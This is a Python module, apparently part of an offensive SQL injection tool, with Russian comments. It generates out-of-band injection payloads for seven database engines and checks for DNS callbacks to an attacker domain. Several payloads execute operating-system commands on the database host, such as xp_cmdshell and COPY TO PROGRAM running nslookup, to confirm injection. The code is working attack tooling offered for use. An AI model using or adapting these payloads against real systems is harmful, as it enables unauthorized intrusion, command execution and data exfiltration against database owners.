"""
sqlo/payloads/oob.py — DNS/OOB канал (перенос OOBChannel из оригинала).

Улучшение: сервер хитов ищется в CWD и рядом с пакетом; добавлен метод
wait_for_hit(timeout) вместо однократной проверки.
"""
from __future__ import annotations

import json
import os
import random
import string
import time
from typing import Dict

OOB_DOMAIN_DEFAULT = "oob.yourdomain.com"  # домен, делегированный oob_dns_server.py


class OOBChannel:
    """Генерация OOB-пейлоадов + проверка попаданий через oob_dns_server.py.
    Сервер пишет хиты в oob_hits.json (или отвечает по TCP-протоколу ниже)."""

    def __init__(self, domain: str = OOB_DOMAIN_DEFAULT, server: str = ""):
        self.domain = domain.rstrip(".")
        self.server = server  # host:port сервера хитов (опционально)
        self._tokens: Dict[str, str] = {}  # token -> param

    def new_token(self, param: str) -> str:
        token = "".join(random.choices(
            string.ascii_lowercase + string.digits, k=10))
        self._tokens[token] = param
        return token

    def payload(self, dbms: str, token: str) -> str:
        bs = chr(92)
        host = f"{token}.{self.domain}"
        if dbms in ("mysql", "mariadb"):
            return ("' AND LOAD_FILE(CONCAT('" + bs * 4 + "', '"
                    + host + "', '" + bs * 2 + "a.txt'))-- -")
        if dbms == "mssql":
            return "'; EXEC master..xp_dirtree '" + bs * 2 + host + bs + "x'--"
        if dbms == "postgresql":
            return f"'; COPY (SELECT '') TO PROGRAM 'nslookup {host}'--"
        if dbms == "oracle":
            return (f"' AND (SELECT UTL_INADDR.GET_HOST_ADDRESS("
                    f"'{host}') FROM DUAL) IS NOT NULL--")
        if dbms == "db2":
            return f"'; CALL SYSPROC.ADMIN_CMD('ping {host}')--"
        if dbms == "clickhouse":
            return f"' AND url('http://{host}/x', 'CSV', 'a String')--"
        if dbms == "sybase":
            return f"'; EXEC master..xp_cmdshell 'nslookup {host}'--"
        return ("' AND (SELECT 1)=(SELECT 1 FROM (SELECT 1) x WHERE "
                "LOAD_FILE('" + bs * 4 + host + bs + "x') IS NOT NULL)-- -")

    # ------------------------------------------------------------------
    def _hits_files(self):
        here = os.path.dirname(os.path.abspath(__file__))
        return [os.path.join(os.getcwd(), "oob_hits.json"),
                os.path.join(here, "..", "..", "oob_hits.json"),
                os.path.join(here, "oob_hits.json")]

    def check_hit(self, token: str) -> bool:
        """Проверить, резолвился ли token.domain (хит в oob_hits.json)."""
        for hits_file in self._hits_files():
            try:
                with open(hits_file, encoding="utf-8") as fp:
                    hits = json.load(fp)
                    if token in hits:
                        return True
            except Exception:
                continue
        return False

    def wait_for_hit(self, token: str, timeout: float = 10.0,
                     interval: float = 1.0) -> bool:
        """Улучшение: ожидание хита с таймаутом (DNS может опаздывать)."""
        t0 = time.time()
        while time.time() - t0 < timeout:
            if self.check_hit(token):
                return True
            time.sleep(interval)
        return False
